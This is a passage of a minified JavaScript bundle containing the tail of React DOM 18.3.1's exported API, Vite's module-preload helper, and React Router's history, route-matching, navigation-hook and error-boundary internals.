    (t = po(e, 1, !1, null, null, n, !1, r, i)),
    (e[nt] = t.current),
    rr(e.nodeType === 8 ? e.parentNode : e),
    new vo(t)
  );
};
Se.findDOMNode = function (e) {
  if (e == null) return null;
  if (e.nodeType === 1) return e;
  var t = e._reactInternals;
  if (t === void 0)
    throw typeof e.render == "function"
      ? Error(S(188))
      : ((e = Object.keys(e).join(",")), Error(S(268, e)));
  return ((e = _u(t)), (e = e === null ? null : e.stateNode), e);
};
Se.flushSync = function (e) {
  return bt(e);
};
Se.hydrate = function (e, t, n) {
  if (!bl(t)) throw Error(S(200));
  return Ul(null, e, t, !0, n);
};
Se.hydrateRoot = function (e, t, n) {
  if (!xo(e)) throw Error(S(405));
  var r = (n != null && n.hydratedSources) || null,
    i = !1,
    s = "",
    o = ld;
  if (
    (n != null &&
      (n.unstable_strictMode === !0 && (i = !0),
      n.identifierPrefix !== void 0 && (s = n.identifierPrefix),
      n.onRecoverableError !== void 0 && (o = n.onRecoverableError)),
    (t = rd(t, null, e, 1, n ?? null, i, !1, s, o)),
    (e[nt] = t.current),
    rr(e),
    r)
  )
    for (e = 0; e < r.length; e++)
      ((n = r[e]),
        (i = n._getVersion),
        (i = i(n._source)),
        t.mutableSourceEagerHydrationData == null
          ? (t.mutableSourceEagerHydrationData = [n, i])
          : t.mutableSourceEagerHydrationData.push(n, i));
  return new Wl(t);
};
Se.render = function (e, t, n) {
  if (!bl(t)) throw Error(S(200));
  return Ul(null, e, t, !1, n);
};
Se.unmountComponentAtNode = function (e) {
  if (!bl(e)) throw Error(S(40));
  return e._reactRootContainer
    ? (bt(function () {
        Ul(null, null, e, !1, function () {
          ((e._reactRootContainer = null), (e[nt] = null));
        });
      }),
      !0)
    : !1;
};
Se.unstable_batchedUpdates = uo;
Se.unstable_renderSubtreeIntoContainer = function (e, t, n, r) {
  if (!bl(n)) throw Error(S(200));
  if (e == null || e._reactInternals === void 0) throw Error(S(38));
  return Ul(e, t, n, !1, r);
};
Se.version = "18.3.1-next-f1338f8080-20240426";
function id() {
  if (
    !(
      typeof __REACT_DEVTOOLS_GLOBAL_HOOK__ > "u" ||
      typeof __REACT_DEVTOOLS_GLOBAL_HOOK__.checkDCE != "function"
    )
  )
    try {
      __REACT_DEVTOOLS_GLOBAL_HOOK__.checkDCE(id);
    } catch (e) {
      console.error(e);
    }
}
(id(), (iu.exports = Se));
var tp = iu.exports,
  Ba = tp;
((Ei.createRoot = Ba.createRoot), (Ei.hydrateRoot = Ba.hydrateRoot));
const np = "modulepreload",
  rp = function (e) {
    return "/" + e;
  },
  za = {},
  lp = function (t, n, r) {
    if (!n || n.length === 0) return t();
    const i = document.getElementsByTagName("link");
    return Promise.all(
      n.map((s) => {
        if (((s = rp(s)), s in za)) return;
        za[s] = !0;
        const o = s.endsWith(".css"),
          a = o ? '[rel="stylesheet"]' : "";
        if (!!r)
          for (let h = i.length - 1; h >= 0; h--) {
            const f = i[h];
            if (f.href === s && (!o || f.rel === "stylesheet")) return;
          }
        else if (document.querySelector(`link[href="${s}"]${a}`)) return;
        const c = document.createElement("link");
        if (
          ((c.rel = o ? "stylesheet" : np),
          o || ((c.as = "script"), (c.crossOrigin = "")),
          (c.href = s),
          document.head.appendChild(c),
          o)
        )
          return new Promise((h, f) => {
            (c.addEventListener("load", h),
              c.addEventListener("error", () =>
                f(new Error(`Unable to preload CSS for ${s}`)),
              ));
          });
      }),
    )
      .then(() => t())
      .catch((s) => {
        const o = new Event("vite:preloadError", { cancelable: !0 });
        if (((o.payload = s), window.dispatchEvent(o), !o.defaultPrevented))
          throw s;
      });
  };
var Fa = "popstate";
function Aa(e) {
  return (
    typeof e == "object" &&
    e != null &&
    "pathname" in e &&
    "search" in e &&
    "hash" in e &&
    "state" in e &&
    "key" in e
  );
}
function ip(e = {}) {
  function t(r, i) {
    var c;
    let s = (c = i.state) == null ? void 0 : c.masked,
      { pathname: o, search: a, hash: u } = s || r.location;
    return js(
      "",
      { pathname: o, search: a, hash: u },
      (i.state && i.state.usr) || null,
      (i.state && i.state.key) || "default",
      s
        ? {
            pathname: r.location.pathname,
            search: r.location.search,
            hash: r.location.hash,
          }
        : void 0,
    );
  }
  function n(r, i) {
    return typeof i == "string" ? i : fr(i);
  }
  return op(t, n, null, e);
}
function U(e, t) {
  if (e === !1 || e === null || typeof e > "u") throw new Error(t);
}
function Oe(e, t) {
  if (!e) {
    typeof console < "u" && console.warn(t);
    try {
      throw new Error(t);
    } catch {}
  }
}
function sp() {
  return Math.random().toString(36).substring(2, 10);
}
function Da(e, t) {
  return {
    usr: e.state,
    key: e.key,
    idx: t,
    masked: e.unstable_mask
      ? { pathname: e.pathname, search: e.search, hash: e.hash }
      : void 0,
  };
}
function js(e, t, n = null, r, i) {
  return {
    pathname: typeof e == "string" ? e : e.pathname,
    search: "",
    hash: "",
    ...(typeof t == "string" ? Sn(t) : t),
    state: n,
    key: (t && t.key) || r || sp(),
    unstable_mask: i,
  };
}
function fr({ pathname: e = "/", search: t = "", hash: n = "" }) {
  return (
    t && t !== "?" && (e += t.charAt(0) === "?" ? t : "?" + t),
    n && n !== "#" && (e += n.charAt(0) === "#" ? n : "#" + n),
    e
  );
}
function Sn(e) {
  let t = {};
  if (e) {
    let n = e.indexOf("#");
    n >= 0 && ((t.hash = e.substring(n)), (e = e.substring(0, n)));
    let r = e.indexOf("?");
    (r >= 0 && ((t.search = e.substring(r)), (e = e.substring(0, r))),
      e && (t.pathname = e));
  }
  return t;
}
function op(e, t, n, r = {}) {
  let { window: i = document.defaultView, v5Compat: s = !1 } = r,
    o = i.history,
    a = "POP",
    u = null,
    c = h();
  c == null && ((c = 0), o.replaceState({ ...o.state, idx: c }, ""));
  function h() {
    return (o.state || { idx: null }).idx;
  }
  function f() {
    a = "POP";
    let k = h(),
      m = k == null ? null : k - c;
    ((c = k), u && u({ action: a, location: g.location, delta: m }));
  }
  function v(k, m) {
    a = "PUSH";
    let p = Aa(k) ? k : js(g.location, k, m);
    (n && n(p, k), (c = h() + 1));
    let d = Da(p, c),
      w = g.createHref(p.unstable_mask || p);
    try {
      o.pushState(d, "", w);
    } catch (N) {
      if (N instanceof DOMException && N.name === "DataCloneError") throw N;
      i.location.assign(w);
    }
    s && u && u({ action: a, location: g.location, delta: 1 });
  }
  function y(k, m) {
    a = "REPLACE";
    let p = Aa(k) ? k : js(g.location, k, m);
    (n && n(p, k), (c = h()));
    let d = Da(p, c),
      w = g.createHref(p.unstable_mask || p);
    (o.replaceState(d, "", w),
      s && u && u({ action: a, location: g.location, delta: 0 }));
  }
  function j(k) {
    return ap(k);
  }
  let g = {
    get action() {
      return a;
    },
    get location() {
      return e(i, o);
    },
    listen(k) {
      if (u) throw new Error("A history only accepts one active listener");
      return (
        i.addEventListener(Fa, f),
        (u = k),
        () => {
          (i.removeEventListener(Fa, f), (u = null));
        }
      );
    },
    createHref(k) {
      return t(i, k);
    },
    createURL: j,
    encodeLocation(k) {
      let m = j(k);
      return { pathname: m.pathname, search: m.search, hash: m.hash };
    },
    push: v,
    replace: y,
    go(k) {
      return o.go(k);
    },
  };
  return g;
}
function ap(e, t = !1) {
  let n = "http://localhost";
  (typeof window < "u" &&
    (n =
      window.location.origin !== "null"
        ? window.location.origin
        : window.location.href),
    U(n, "No window.location.(origin|href) available to create URL"));
  let r = typeof e == "string" ? e : fr(e);
  return (
    (r = r.replace(/ $/, "%20")),
    !t && r.startsWith("//") && (r = n + r),
    new URL(r, n)
  );
}
function sd(e, t, n = "/") {
  return up(e, t, n, !1);
}
function up(e, t, n, r) {
  let i = typeof t == "string" ? Sn(t) : t,
    s = it(i.pathname || "/", n);
  if (s == null) return null;
  let o = od(e);
  cp(o);
  let a = null;
  for (let u = 0; a == null && u < o.length; ++u) {
    let c = wp(s);
    a = yp(o[u], c, r);
  }
  return a;
}
function od(e, t = [], n = [], r = "", i = !1) {
  let s = (o, a, u = i, c) => {
    let h = {
      relativePath: c === void 0 ? o.path || "" : c,
      caseSensitive: o.caseSensitive === !0,
      childrenIndex: a,
      route: o,
    };
    if (h.relativePath.startsWith("/")) {
      if (!h.relativePath.startsWith(r) && u) return;
      (U(
        h.relativePath.startsWith(r),
        `Absolute route path "${h.relativePath}" nested under path "${r}" is not valid. An absolute child route path must start with the combined path of all its parent routes.`,
      ),
        (h.relativePath = h.relativePath.slice(r.length)));
    }
    let f = qe([r, h.relativePath]),
      v = n.concat(h);
    (o.children &&
      o.children.length > 0 &&
      (U(
        o.index !== !0,
        `Index routes must not have child routes. Please remove all child routes from route path "${f}".`,
      ),
      od(o.children, t, v, f, u)),
      !(o.path == null && !o.index) &&
        t.push({ path: f, score: xp(f, o.index), routesMeta: v }));
  };
  return (
    e.forEach((o, a) => {
      var u;
      if (o.path === "" || !((u = o.path) != null && u.includes("?"))) s(o, a);
      else for (let c of ad(o.path)) s(o, a, !0, c);
    }),
    t
  );
}
function ad(e) {
  let t = e.split("/");
  if (t.length === 0) return [];
  let [n, ...r] = t,
    i = n.endsWith("?"),
    s = n.replace(/\?$/, "");
  if (r.length === 0) return i ? [s, ""] : [s];
  let o = ad(r.join("/")),
    a = [];
  return (
    a.push(...o.map((u) => (u === "" ? s : [s, u].join("/")))),
    i && a.push(...o),
    a.map((u) => (e.startsWith("/") && u === "" ? "/" : u))
  );
}
function cp(e) {
  e.sort((t, n) =>
    t.score !== n.score
      ? n.score - t.score
      : gp(
          t.routesMeta.map((r) => r.childrenIndex),
          n.routesMeta.map((r) => r.childrenIndex),
        ),
  );
}
var dp = /^:[\w-]+$/,
  fp = 3,
  hp = 2,
  pp = 1,
  mp = 10,
  vp = -2,
  Oa = (e) => e === "*";
function xp(e, t) {
  let n = e.split("/"),
    r = n.length;
  return (
    n.some(Oa) && (r += vp),
    t && (r += hp),
    n
      .filter((i) => !Oa(i))
      .reduce((i, s) => i + (dp.test(s) ? fp : s === "" ? pp : mp), r)
  );
}
function gp(e, t) {
  return e.length === t.length && e.slice(0, -1).every((r, i) => r === t[i])
    ? e[e.length - 1] - t[t.length - 1]
    : 0;
}
function yp(e, t, n = !1) {
  let { routesMeta: r } = e,
    i = {},
    s = "/",
    o = [];
  for (let a = 0; a < r.length; ++a) {
    let u = r[a],
      c = a === r.length - 1,
      h = s === "/" ? t : t.slice(s.length) || "/",
      f = _l(
        { path: u.relativePath, caseSensitive: u.caseSensitive, end: c },
        h,
      ),
      v = u.route;
    if (
      (!f &&
        c &&
        n &&
        !r[r.length - 1].route.index &&
        (f = _l(
          { path: u.relativePath, caseSensitive: u.caseSensitive, end: !1 },
          h,
        )),
      !f)
    )
      return null;
    (Object.assign(i, f.params),
      o.push({
        params: i,
        pathname: qe([s, f.pathname]),
        pathnameBase: Cp(qe([s, f.pathnameBase])),
        route: v,
      }),
      f.pathnameBase !== "/" && (s = qe([s, f.pathnameBase])));
  }
  return o;
}
function _l(e, t) {
  typeof e == "string" && (e = { path: e, caseSensitive: !1, end: !0 });
  let [n, r] = jp(e.path, e.caseSensitive, e.end),
    i = t.match(n);
  if (!i) return null;
  let s = i[0],
    o = s.replace(/(.)\/+$/, "$1"),
    a = i.slice(1);
  return {
    params: r.reduce((c, { paramName: h, isOptional: f }, v) => {
      if (h === "*") {
        let j = a[v] || "";
        o = s.slice(0, s.length - j.length).replace(/(.)\/+$/, "$1");
      }
      const y = a[v];
      return (
        f && !y ? (c[h] = void 0) : (c[h] = (y || "").replace(/%2F/g, "/")),
        c
      );
    }, {}),
    pathname: s,
    pathnameBase: o,
    pattern: e,
  };
}
function jp(e, t = !1, n = !0) {
  Oe(
    e === "*" || !e.endsWith("*") || e.endsWith("/*"),
    `Route path "${e}" will be treated as if it were "${e.replace(/\*$/, "/*")}" because the \`*\` character must always follow a \`/\` in the pattern. To get rid of this warning, please change the route path to "${e.replace(/\*$/, "/*")}".`,
  );
  let r = [],
    i =
      "^" +
      e
        .replace(/\/*\*?$/, "")
        .replace(/^\/*/, "/")
        .replace(/[\\.*+^${}|()[\]]/g, "\\$&")
        .replace(/\/:([\w-]+)(\?)?/g, (o, a, u, c, h) => {
          if ((r.push({ paramName: a, isOptional: u != null }), u)) {
            let f = h.charAt(c + o.length);
            return f && f !== "/" ? "/([^\\/]*)" : "(?:/([^\\/]*))?";
          }
          return "/([^\\/]+)";
        })
        .replace(/\/([\w-]+)\?(\/|$)/g, "(/$1)?$2");
  return (
    e.endsWith("*")
      ? (r.push({ paramName: "*" }),
        (i += e === "*" || e === "/*" ? "(.*)$" : "(?:\\/(.+)|\\/*)$"))
      : n
        ? (i += "\\/*$")
        : e !== "" && e !== "/" && (i += "(?:(?=\\/|$))"),
    [new RegExp(i, t ? void 0 : "i"), r]
  );
}
function wp(e) {
  try {
    return e
      .split("/")
      .map((t) => decodeURIComponent(t).replace(/\//g, "%2F"))
      .join("/");
  } catch (t) {
    return (
      Oe(
        !1,
        `The URL path "${e}" could not be decoded because it is a malformed URL segment. This is probably due to a bad percent encoding (${t}).`,
      ),
      e
    );
  }
}
function it(e, t) {
  if (t === "/") return e;
  if (!e.toLowerCase().startsWith(t.toLowerCase())) return null;
  let n = t.endsWith("/") ? t.length - 1 : t.length,
    r = e.charAt(n);
  return r && r !== "/" ? null : e.slice(n) || "/";
}
var kp = /^(?:[a-z][a-z0-9+.-]*:|\/\/)/i;
function Np(e, t = "/") {
  let {
      pathname: n,
      search: r = "",
      hash: i = "",
    } = typeof e == "string" ? Sn(e) : e,
    s;
  return (
    n
      ? ((n = n.replace(/\/\/+/g, "/")),
        n.startsWith("/") ? (s = Wa(n.substring(1), "/")) : (s = Wa(n, t)))
      : (s = t),
    { pathname: s, search: _p(r), hash: Ep(i) }
  );
}
function Wa(e, t) {
  let n = t.replace(/\/+$/, "").split("/");
  return (
    e.split("/").forEach((i) => {
      i === ".." ? n.length > 1 && n.pop() : i !== "." && n.push(i);
    }),
    n.length > 1 ? n.join("/") : "/"
  );
}
function ki(e, t, n, r) {
  return `Cannot include a '${e}' character in a manually specified \`to.${t}\` field [${JSON.stringify(r)}].  Please separate it out to the \`to.${n}\` field. Alternatively you may provide the full path as a string in <Link to="..."> and the router will parse it for you.`;
}
function Sp(e) {
  return e.filter(
    (t, n) => n === 0 || (t.route.path && t.route.path.length > 0),
  );
}
function go(e) {
  let t = Sp(e);
  return t.map((n, r) => (r === t.length - 1 ? n.pathname : n.pathnameBase));
}
function Hl(e, t, n, r = !1) {
  let i;
  typeof e == "string"
    ? (i = Sn(e))
    : ((i = { ...e }),
      U(
        !i.pathname || !i.pathname.includes("?"),
        ki("?", "pathname", "search", i),
      ),
      U(
        !i.pathname || !i.pathname.includes("#"),
        ki("#", "pathname", "hash", i),
      ),
      U(!i.search || !i.search.includes("#"), ki("#", "search", "hash", i)));
  let s = e === "" || i.pathname === "",
    o = s ? "/" : i.pathname,
    a;
  if (o == null) a = n;
  else {
    let f = t.length - 1;
    if (!r && o.startsWith("..")) {
      let v = o.split("/");
      for (; v[0] === ".."; ) (v.shift(), (f -= 1));
      i.pathname = v.join("/");
    }
    a = f >= 0 ? t[f] : "/";
  }
  let u = Np(i, a),
    c = o && o !== "/" && o.endsWith("/"),
    h = (s || o === ".") && n.endsWith("/");
  return (!u.pathname.endsWith("/") && (c || h) && (u.pathname += "/"), u);
}
var qe = (e) => e.join("/").replace(/\/\/+/g, "/"),
  Cp = (e) => e.replace(/\/+$/, "").replace(/^\/*/, "/"),
  _p = (e) => (!e || e === "?" ? "" : e.startsWith("?") ? e : "?" + e),
  Ep = (e) => (!e || e === "#" ? "" : e.startsWith("#") ? e : "#" + e),
  Lp = class {
    constructor(e, t, n, r = !1) {
      ((this.status = e),
        (this.statusText = t || ""),
        (this.internal = r),
        n instanceof Error
          ? ((this.data = n.toString()), (this.error = n))
          : (this.data = n));
    }
  };
function Pp(e) {
  return (
    e != null &&
    typeof e.status == "number" &&
    typeof e.statusText == "string" &&
    typeof e.internal == "boolean" &&
    "data" in e
  );
}
function Rp(e) {
  return (
    e
      .map((t) => t.route.path)
      .filter(Boolean)
      .join("/")
      .replace(/\/\/*/g, "/") || "/"
  );
}
var ud =
  typeof window < "u" &&
  typeof window.document < "u" &&
  typeof window.document.createElement < "u";
function cd(e, t) {
  let n = e;
  if (typeof n != "string" || !kp.test(n))
    return { absoluteURL: void 0, isExternal: !1, to: n };
  let r = n,
    i = !1;
  if (ud)
    try {
      let s = new URL(window.location.href),
        o = n.startsWith("//") ? new URL(s.protocol + n) : new URL(n),
        a = it(o.pathname, t);
      o.origin === s.origin && a != null
        ? (n = a + o.search + o.hash)
        : (i = !0);
    } catch {
      Oe(
        !1,
        `<Link to="${n}"> contains an invalid URL which will probably break when clicked - please update to a valid URL path.`,
      );
    }
  return { absoluteURL: r, isExternal: i, to: n };
}
Object.getOwnPropertyNames(Object.prototype).sort().join("\0");
var dd = ["POST", "PUT", "PATCH", "DELETE"];
new Set(dd);
var Mp = ["GET", ...dd];
new Set(Mp);
var Cn = x.createContext(null);
Cn.displayName = "DataRouter";
var Vl = x.createContext(null);
Vl.displayName = "DataRouterState";
var fd = x.createContext(!1);
function Tp() {
  return x.useContext(fd);
}
var hd = x.createContext({ isTransitioning: !1 });
hd.displayName = "ViewTransition";
var $p = x.createContext(new Map());
$p.displayName = "Fetchers";
var Ip = x.createContext(null);
Ip.displayName = "Await";
var _e = x.createContext(null);
_e.displayName = "Navigation";
var gr = x.createContext(null);
gr.displayName = "Location";
var Ye = x.createContext({ outlet: null, matches: [], isDataRoute: !1 });
Ye.displayName = "Route";
var yo = x.createContext(null);
yo.displayName = "RouteError";
var pd = "REACT_ROUTER_ERROR",
  Bp = "REDIRECT",
  zp = "ROUTE_ERROR_RESPONSE";
function Fp(e) {
  if (e.startsWith(`${pd}:${Bp}:{`))
    try {
      let t = JSON.parse(e.slice(28));
      if (
        typeof t == "object" &&
        t &&
        typeof t.status == "number" &&
        typeof t.statusText == "string" &&
        typeof t.location == "string" &&
        typeof t.reloadDocument == "boolean" &&
        typeof t.replace == "boolean"
      )
        return t;
    } catch {}
}
function Ap(e) {
  if (e.startsWith(`${pd}:${zp}:{`))
    try {
      let t = JSON.parse(e.slice(40));
      if (
        typeof t == "object" &&
        t &&
        typeof t.status == "number" &&
        typeof t.statusText == "string"
      )
        return new Lp(t.status, t.statusText, t.data);
    } catch {}
}
function Dp(e, { relative: t } = {}) {
  U(_n(), "useHref() may be used only in the context of a <Router> component.");
  let { basename: n, navigator: r } = x.useContext(_e),
    { hash: i, pathname: s, search: o } = yr(e, { relative: t }),
    a = s;
  return (
    n !== "/" && (a = s === "/" ? n : qe([n, s])),
    r.createHref({ pathname: a, search: o, hash: i })
  );
}
function _n() {
  return x.useContext(gr) != null;
}
function Ke() {
  return (
    U(
      _n(),
      "useLocation() may be used only in the context of a <Router> component.",
    ),
    x.useContext(gr).location
  );
}
var md =
  "You should call navigate() in a React.useEffect(), not when your component is first rendered.";
function vd(e) {
  x.useContext(_e).static || x.useLayoutEffect(e);
}
function Lt() {
  let { isDataRoute: e } = x.useContext(Ye);
  return e ? Jp() : Op();
}
function Op() {
  U(
    _n(),
    "useNavigate() may be used only in the context of a <Router> component.",
  );
  let e = x.useContext(Cn),
    { basename: t, navigator: n } = x.useContext(_e),
    { matches: r } = x.useContext(Ye),
    { pathname: i } = Ke(),
    s = JSON.stringify(go(r)),
    o = x.useRef(!1);
  return (
    vd(() => {
      o.current = !0;
    }),
    x.useCallback(
      (u, c = {}) => {
        if ((Oe(o.current, md), !o.current)) return;
        if (typeof u == "number") {
          n.go(u);
          return;
        }
        let h = Hl(u, JSON.parse(s), i, c.relative === "path");
        (e == null &&
          t !== "/" &&
          (h.pathname = h.pathname === "/" ? t : qe([t, h.pathname])),
          (c.replace ? n.replace : n.push)(h, c.state, c));
      },
      [t, n, s, i, e],
    )
  );
}
x.createContext(null);
function yr(e, { relative: t } = {}) {
  let { matches: n } = x.useContext(Ye),
    { pathname: r } = Ke(),
    i = JSON.stringify(go(n));
  return x.useMemo(() => Hl(e, JSON.parse(i), r, t === "path"), [e, i, r, t]);
}
function Wp(e, t) {
  return xd(e, t);
}
function xd(e, t, n) {
  var k;
  U(
    _n(),
    "useRoutes() may be used only in the context of a <Router> component.",
  );
  let { navigator: r } = x.useContext(_e),
    { matches: i } = x.useContext(Ye),
    s = i[i.length - 1],
    o = s ? s.params : {},
    a = s ? s.pathname : "/",
    u = s ? s.pathnameBase : "/",
    c = s && s.route;
  {
    let m = (c && c.path) || "";
    yd(
      a,
      !c || m.endsWith("*") || m.endsWith("*?"),
      `You rendered descendant <Routes> (or called \`useRoutes()\`) at "${a}" (under <Route path="${m}">) but the parent route path has no trailing "*". This means if you navigate deeper, the parent won't match anymore and therefore the child routes will never render.

Please change the parent <Route path="${m}"> to <Route path="${m === "/" ? "*" : `${m}/*`}">.`,
    );
  }
  let h = Ke(),
    f;
  if (t) {
    let m = typeof t == "string" ? Sn(t) : t;
    (U(
      u === "/" || ((k = m.pathname) == null ? void 0 : k.startsWith(u)),
      `When overriding the location using \`<Routes location>\` or \`useRoutes(routes, location)\`, the location pathname must begin with the portion of the URL pathname that was matched by all parent routes. The current pathname base is "${u}" but pathname "${m.pathname}" was given in the \`location\` prop.`,
    ),
      (f = m));
  } else f = h;
  let v = f.pathname || "/",
    y = v;
  if (u !== "/") {
    let m = u.replace(/^\//, "").split("/");
    y = "/" + v.replace(/^\//, "").split("/").slice(m.length).join("/");
  }
  let j = sd(e, { pathname: y });
  (Oe(
    c || j != null,
    `No routes matched location "${f.pathname}${f.search}${f.hash}" `,
  ),
    Oe(
      j == null ||
        j[j.length - 1].route.element !== void 0 ||
        j[j.length - 1].route.Component !== void 0 ||
        j[j.length - 1].route.lazy !== void 0,
      `Matched leaf route at location "${f.pathname}${f.search}${f.hash}" does not have an element or Component. This means it will render an <Outlet /> with a null value by default resulting in an "empty" page.`,
    ));
  let g = Qp(
    j &&
      j.map((m) =>
        Object.assign({}, m, {
          params: Object.assign({}, o, m.params),
          pathname: qe([
            u,
            r.encodeLocation
              ? r.encodeLocation(
                  m.pathname
                    .replace(/%/g, "%25")
                    .replace(/\?/g, "%3F")
                    .replace(/#/g, "%23"),
                ).pathname
              : m.pathname,
          ]),
          pathnameBase:
            m.pathnameBase === "/"
              ? u
              : qe([
                  u,
                  r.encodeLocation
                    ? r.encodeLocation(
                        m.pathnameBase
                          .replace(/%/g, "%25")
                          .replace(/\?/g, "%3F")
                          .replace(/#/g, "%23"),
                      ).pathname
                    : m.pathnameBase,
                ]),
        }),
      ),
    i,
    n,
  );
  return t && g
    ? x.createElement(
        gr.Provider,
        {
          value: {
            location: {
              pathname: "/",
              search: "",
              hash: "",
              state: null,
              key: "default",
              unstable_mask: void 0,
              ...f,
            },
            navigationType: "POP",
          },
        },
        g,
      )
    : g;
}
function bp() {
  let e = Gp(),
    t = Pp(e)
      ? `${e.status} ${e.statusText}`
      : e instanceof Error
        ? e.message
        : JSON.stringify(e),
    n = e instanceof Error ? e.stack : null,
    r = "rgba(200,200,200, 0.5)",
    i = { padding: "0.5rem", backgroundColor: r },
    s = { padding: "2px 4px", backgroundColor: r },
    o = null;
  return (
    console.error("Error handled by React Router default ErrorBoundary:", e),
    (o = x.createElement(
      x.Fragment,
      null,
      x.createElement("p", null, "💿 Hey developer 👋"),
      x.createElement(
        "p",
        null,
        "You can provide a way better UX than this when your app throws errors by providing your own ",
        x.createElement("code", { style: s }, "ErrorBoundary"),
        " or",
        " ",
        x.createElement("code", { style: s }, "errorElement"),
        " prop on your route.",
      ),
    )),
    x.createElement(
      x.Fragment,
      null,
      x.createElement("h2", null, "Unexpected Application Error!"),
      x.createElement("h3", { style: { fontStyle: "italic" } }, t),
      n ? x.createElement("pre", { style: i }, n) : null,
      o,
    )
  );
}
var Up = x.createElement(bp, null),
  gd = class extends x.Component {
    constructor(e) {
      (super(e),
        (this.state = {
          location: e.location,
          revalidation: e.revalidation,
          error: e.error,
        }));
    }
    static getDerivedStateFromError(e) {
      return { error: e };
    }
    static getDerivedStateFromProps(e, t) {
      return t.location !== e.location ||
        (t.revalidation !== "idle" && e.revalidation === "idle")
        ? { error: e.error, location: e.location, revalidation: e.revalidation }
        : {
            error: e.error !== void 0 ? e.error : t.error,
            location: t.location,
            revalidation: e.revalidation || t.revalidation,
          };
    }
    componentDidCatch(e, t) {
      this.props.onError
        ? this.props.onError(e, t)
        : console.error(
            "React Router caught the following error during render",
            e,
          );
    }
    render() {
      let e = this.state.error;
      if (
        this.context &&
        typeof e == "object" &&
        e &&
        "digest" in e &&
        typeof e.digest == "string"
      ) {
        const n = Ap(e.digest);
        n && (e = n);
      }
      let t =
        e !== void 0
          ? x.createElement(
              Ye.Provider,
              { value: this.props.routeContext },
              x.createElement(yo.Provider, {
                value: e,
                children: this.props.component,
              }),
            )
          : this.props.children;
      return this.context ? x.createElement(Hp, { error: e }, t) : t;
    }
  };
gd.contextType = fd;
var Ni = new WeakMap();
function Hp({ children: e, error: t }) {
  let { basename: n } = x.useContext(_e);
  if (
    typeof t == "object" &&
    t &&
    "digest" in t &&
    typeof t.digest == "string"
  ) {
    let r = Fp(t.digest);
    if (r) {
      let i = Ni.get(t);
      if (i) throw i;
      let s = cd(r.location, n);
      if (ud && !Ni.get(t))
        if (s.isExternal || r.reloadDocument)
          window.location.href = s.absoluteURL || s.to;
        else {
          const o = Promise.resolve().then(() =>
            window.__reactRouterDataRouter.navigate(s.to, {
              replace: r.replace,
            }),
          );
          throw (Ni.set(t, o), o);
        }
      return x.createElement("meta", {
        httpEquiv: "refresh",
        content: `0;url=${s.absoluteURL || s.to}`,
      });
    }
  }
  return e;
}
function Vp({ routeContext: e, match: t, children: n }) {
  let r = x.useContext(Cn);
  return (
    r &&
      r.static &&
      r.staticContext &&
      (t.route.errorElement || t.route.ErrorBoundary) &&
      (r.staticContext._deepestRenderedBoundaryId = t.route.id),
    x.createElement(Ye.Provider, { value: e }, n)
  );
}
function Qp(e, t = [], n) {
  let r = n == null ? void 0 : n.state;
  if (e == null) {
    if (!r) return null;
    if (r.errors) e = r.matches;
    else if (t.length === 0 && !r.initialized && r.matches.length > 0)
      e = r.matches;
    else return null;
  }
  let i = e,
    s = r == null ? void 0 : r.errors;
  if (s != null) {
    let h = i.findIndex(
      (f) => f.route.id && (s == null ? void 0 : s[f.route.id]) !== void 0,
    );
    (U(
      h >= 0,
      `Could not find a matching route for errors on route IDs: ${Object.keys(s).join(",")}`,
    ),
      (i = i.slice(0, Math.min(i.length, h + 1))));
  }
  let o = !1,
    a = -1;
  if (n && r) {
    o = r.renderFallback;
    for (let h = 0; h < i.length; h++) {
      let f = i[h];
      if (
        ((f.route.HydrateFallback || f.route.hydrateFallbackElement) && (a = h),
        f.route.id)
      ) {
        let { loaderData: v, errors: y } = r,
          j =
            f.route.loader &&
            !v.hasOwnProperty(f.route.id) &&
            (!y || y[f.route.id] === void 0);
        if (f.route.lazy || j) {
          (n.isStatic && (o = !0),
            a >= 0 ? (i = i.slice(0, a + 1)) : (i = [i[0]]));
          break;
        }
      }
    }
  }
  let u = n == null ? void 0 : n.onError,
    c =
      r && u
        ? (h, f) => {
            var v, y;
            u(h, {
              location: r.location,
              params:
                ((y = (v = r.matches) == null ? void 0 : v[0]) == null
                  ? void 0
                  : y.params) ?? {},
              unstable_pattern: Rp(r.matches),
              errorInfo: f,
            });
          }
        : void 0;
  return i.reduceRight((h, f, v) => {
    let y,
      j = !1,
      g = null,
      k = null;
    r &&
      ((y = s && f.route.id ? s[f.route.id] : void 0),
      (g = f.route.errorElement || Up),
      o &&
        (a < 0 && v === 0
          ? (yd(
              "route-fallback",
              !1,
              "No `HydrateFallback` element provided to render during initial hydration",
            ),
            (j = !0),
            (k = null))
          : a === v &&
            ((j = !0), (k = f.route.hydrateFallbackElement || null))));
    let m = t.concat(i.slice(0, v + 1)),
      p = () => {
        let d;
        return (
          y
            ? (d = g)
            : j
              ? (d = k)
              : f.route.Component
                ? (d = x.createElement(f.route.Component, null))
                : f.route.element
                  ? (d = f.route.element)
                  : (d = h),
          x.createElement(Vp, {
            match: f,
            routeContext: { outlet: h, matches: m, isDataRoute: r != null },
            children: d,
          })
        );
      };
    return r && (f.route.ErrorBoundary || f.route.errorElement || v === 0)
      ? x.createElement(gd, {
          location: r.location,
          revalidation: r.revalidation,
          component: g,
          error: y,
          children: p(),
          routeContext: { outlet: null, matches: m, isDataRoute: !0 },
          onError: c,
        })
      : p();
  }, null);
}
function jo(e) {
  return `${e} must be used within a data router.  See https://reactrouter.com/en/main/routers/picking-a-router.`;
}
function qp(e) {
  let t = x.useContext(Cn);
  return (U(t, jo(e)), t);
}
function Yp(e) {
  let t = x.useContext(Vl);
  return (U(t, jo(e)), t);
}
function Kp(e) {
  let t = x.useContext(Ye);
  return (U(t, jo(e)), t);
}
function wo(e) {
  let t = Kp(e),
    n = t.matches[t.matches.length - 1];
  return (
    U(n.route.id, `${e} can only be used on routes that contain a unique "id"`),
    n.route.id
  );
}
function Xp() {
  return wo("useRouteId");
}
function Gp() {
  var r;
  let e = x.useContext(yo),
    t = Yp("useRouteError"),
    n = wo("useRouteError");
  return e !== void 0 ? e : (r = t.errors) == null ? void 0 : r[n];
}
function Jp() {
  let { router: e } = qp("useNavigate"),
    t = wo("useNavigate"),
    n = x.useRef(!1);
  return (
    vd(() => {
      n.current = !0;
    }),
    x.useCallback(
      async (i, s = {}) => {
        (Oe(n.current, md),
          n.current &&
            (typeof i == "number"
              ? await e.navigate(i)
              : await e.navigate(i, { fromRouteId: t, ...s })));
      },
      [e, t],
    )
  );
}
var ba = {};
function yd(e, t, n) {
  !t && !ba[e] && ((ba[e] = !0), Oe(!1, n));
}
x.memo(Zp);
